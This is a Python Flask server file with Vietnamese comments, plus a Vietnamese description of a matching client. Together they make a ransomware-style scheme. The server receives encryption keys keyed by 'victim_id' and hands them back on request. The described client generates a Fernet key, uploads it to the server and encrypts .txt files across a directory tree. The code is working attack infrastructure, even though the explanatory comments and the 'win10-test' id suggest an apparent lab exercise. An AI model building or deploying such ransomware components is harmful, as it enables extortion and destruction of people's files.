# server.py
from flask import Flask, request#Import Flask để tạo web server nhỏ; request dùng để đọc dữ liệu gửi tới (form / query params / body).

app = Flask(__name__)#khởi tạo ứng dụng Flask
keys = {}  # biến dictionary (ở bộ nhớ RAM của tiến trình) để lưu các key, mapping victim_id -> key. Lưu ý: đây là lưu tạm trong bộ nhớ, không bền qua khởi động lại server.

@app.route("/upload_key", methods=["POST"])#Định nghĩa endpoint HTTP POST /upload_key.
def upload_key():
    victim_id = request.form.get("victim_id")#lấy giá trị victim_id từ form data (application/x-www-form-urlencoded hoặc multipart).
    key = request.form.get("key")#lấy giá trị key.

#Nếu có cả victim_id và key, lưu vào dictionary keys với khóa là victim_id.
    if victim_id and key:
        keys[victim_id] = key
        print(f"[+] Nhận key từ {victim_id}: {key}")
        return "Key uploaded"
    return "Missing victim_id or key", 400#Trả về chuỗi "Key uploaded" với status 200 khi thành công; nếu thiếu param, trả về message và status 400 (Bad Request).

@app.route("/get_key")#Định nghĩa endpoint GET /get_key.
def get_key():
    victim_id = request.args.get("victim_id")#Lấy victim_id từ query string (/get_key?victim_id=win10-test).
    if victim_id in keys:#Nếu tồn tại trong keys, trả về value (chuỗi khoá).

#Nếu không, trả về message và status 404.
        return keys[victim_id]
    return "No key for this victim", 404

if __name__ == "__main__":#Nếu chạy file trực tiếp (không import), Flask server chạy trên host 0.0.0.0 (lắng nghe mọi interface) và port 5000.
    app.run(host="0.0.0.0", port=5000)
server.py (Flask): nhận và lưu khoá theo victim_id.

Script Python (client) sử dụng cryptography.Fernet để:

Tạo hoặc load key từ file victim.key.

Nếu tạo mới, POST key lên http://{server_ip}:5000/upload_key với victim_id và key.

Dùng key đó để mã hoá file .txt trên root_path (duyệt bằng os.walk).

Tương tác cụ thể:

Client POST /upload_key gửi data={"victim_id": ..., "key": ...}, server nhận và giữ trong biến keys.

Kẻ tấn công (hoặc bạn) có thể truy vấn /get_key?victim_id=... để lấy lại khoá đã gửi (nếu server vẫn lưu).
